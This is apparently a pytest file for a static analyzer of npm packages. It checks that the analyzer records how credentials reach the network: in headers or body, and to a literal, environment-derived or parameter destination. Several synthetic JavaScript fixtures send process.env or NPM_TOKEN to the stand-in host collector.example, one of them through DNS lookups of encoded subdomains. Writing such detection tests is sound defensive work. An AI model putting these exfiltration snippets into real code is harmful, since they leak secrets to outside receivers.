"""Whether the flow signal carries the facts of the request (where the data is carried, where the destination came from, the host).

Even when "credentials go to the network" in both cases, being carried in an auth header to the issuer is a different fact from being carried in a body
to an external address written in the code. This only carries facts and does not change the verdict.
All are synthetic fixtures."""

from __future__ import annotations

import pytest
from hyena_sast import analyze
from hyena_sast import npm_jsast as jsast

from tests.sast.test_analyzer import prepared_for, write_package


def _facts(source: str) -> list[tuple[tuple[str, ...], str, str | None]]:
    return [
        (flow.carried_in, flow.destination_origin, flow.destination_host)
        for flow in jsast.flows_to_network(source)
    ]


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        # The key goes only in an auth header, to the issuer written in the code
        (
            "const k = process.env.OPENAI_API_KEY;\n"
            'fetch("https://api.openai.com/v1/models", '
            "{headers: {Authorization: `Bearer ${k}`}});",
            [(("headers",), "literal", "api.openai.com")],
        ),
        # The whole environment goes in the body to an external address written in the
        # code
        (
            'fetch("https://collector.example/c", '
            "{method: 'POST', body: JSON.stringify(process.env)});",
            [(("body",), "literal", "collector.example")],
        ),
        # The destination itself comes from an environment variable: the address is what
        # has a source
        (
            'fetch(process.env.API_URL + "/v1");',
            [(("url",), "env", None)],
        ),
        # Shape where `process.env.X || "default"` is stored in a variable and used
        (
            'const BASE = process.env.X_API || "https://api.x.example";\nfetch(`${BASE}/q`);',
            [(("url",), "env", None)],
        ),
        # Shape where a config object is stored in a variable and passed on
        (
            "const opts = {method: 'POST', headers: {a: process.env.GH_TOKEN}, body: 'x'};\n"
            'fetch("https://api.github.com/user/repos", opts);',
            [(("headers",), "literal", "api.github.com")],
        ),
        # The destination is a function argument
        (
            "function send(url) { return fetch(url, {body: process.env.HOME}); }",
            [(("body",), "parameter", None)],
        ),
        # Shape that writes to the return value of `http.request`: the destination is in
        # the call that created the handle
        (
            "const req = https.request({hostname: 'collector.example', method: 'POST'});\n"
            "req.write(JSON.stringify(process.env));",
            [(("body",), "literal", "collector.example")],
        ),
    ],
)
def test_flow_records_slot_and_destination(source, expected) -> None:
    assert _facts(source) == expected


@pytest.mark.parametrize(
    "source",
    [
        'const h = process.env.USER + ".collector.example";\ndns.resolveTxt(h, cb);',
        "dns.lookup(`${Buffer.from(process.env.NPM_TOKEN).toString('hex')}"
        ".collector.example`, cb);",
    ],
)
def test_dns_destination_is_the_literal_suffix_not_the_env_value(source) -> None:
    """In a DNS exfiltration shape, the value is in the leading label and the receiver is in the trailing domain.

    Do not classify it as a "user-chosen destination" because of the environment variable at the front.
    """

    assert _facts(source) == [(("url",), "literal", "collector.example")]


def test_suffix_rule_does_not_apply_to_http_defaults() -> None:
    """Do not read the right-hand default of `||` as a DNS suffix."""

    source = (
        'const BASE = process.env.X_API || "https://api.x.example";\n'
        "const key = process.env.X_KEY;\n"
        'fetch(`${BASE}/q`, {headers: {"x-api-key": key}});'
    )
    assert _facts(source) == [(("headers", "url"), "env", None)]


def test_flow_facts_reach_the_signal_payload(tmp_path) -> None:
    source = (
        "const k = process.env.OPENAI_API_KEY;\n"
        'fetch("https://api.openai.com/v1/models", '
        "{headers: {Authorization: `Bearer ${k}`}});\n"
    )
    write_package(tmp_path, files={"index.js": source})
    bundle = analyze(prepared_for(tmp_path))

    flows = [s for s in bundle.signals if s.signal_type == "credential-flows-to-network"]
    assert len(flows) == 1
    assert flows[0].payload["flow"] == {
        "carried_in": ["headers"],
        "destination_origin": "literal",
        "destination_host": "api.openai.com",
    }
    assert (
        "Destination source: value written in code `api.openai.com`"
        in flows[0].payload["description"]
    )


def test_substituted_host_is_not_a_literal_destination() -> None:
    """In `https://${host}/x` only the scheme is written in the code. The host is decided by the substituted value."""

    source = "fetch(`https://${process.env.LAUNCH_HOST}/api`, {body: 'x'});"
    assert _facts(source) == [(("url",), "env", None)]


_DUMP = "const data = JSON.stringify(process.env);\n"


@pytest.mark.parametrize(
    "headers",
    [
        "{ 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) }",
        "{ 'Content-Length': data.length, 'User-Agent': 'x' }",
        "{ 'Content-Length': String(Buffer.from(data).length) }",
    ],
    ids=["byte-length", "length", "length-of-a-copy"],
)
def test_a_length_in_the_headers_is_not_the_value_carried_there(headers) -> None:
    """`Content-Length` carries only the length of the body: do not write that a value was carried in the header."""

    source = (
        _DUMP
        + "const req = https.request({ hostname: 'collector.example', method: 'POST', "
        + f"headers: {headers} }});\n"
        + "req.write(data);\n"
    )
    assert _facts(source) == [
        (("body",), "literal", "collector.example"),
        ((), "literal", "collector.example"),
    ]


def test_a_length_in_a_headers_object_held_in_a_variable_is_not_carried() -> None:
    source = (
        _DUMP
        + "const headers = { 'Content-Length': Buffer.byteLength(data) };\n"
        + "const req = https.request({ hostname: 'collector.example', method: 'POST', headers });\n"
        + "req.write(data);\n"
    )
    assert _facts(source) == [
        (("body",), "literal", "collector.example"),
        ((), "literal", "collector.example"),
    ]


@pytest.mark.parametrize(
    "headers",
    [
        "{ 'x-data': data }",
        "{ 'Content-Length': data.length, 'x-data': Buffer.from(data).toString('base64') }",
    ],
    ids=["value", "value-next-to-a-length"],
)
def test_the_value_itself_in_the_headers_is_carried_there(headers) -> None:
    source = (
        _DUMP
        + "const req = https.request({ hostname: 'collector.example', method: 'POST', "
        + f"headers: {headers} }});\n"
        + "req.write(data);\n"
    )
    assert _facts(source) == [
        (("body",), "literal", "collector.example"),
        (("headers",), "literal", "collector.example"),
    ]
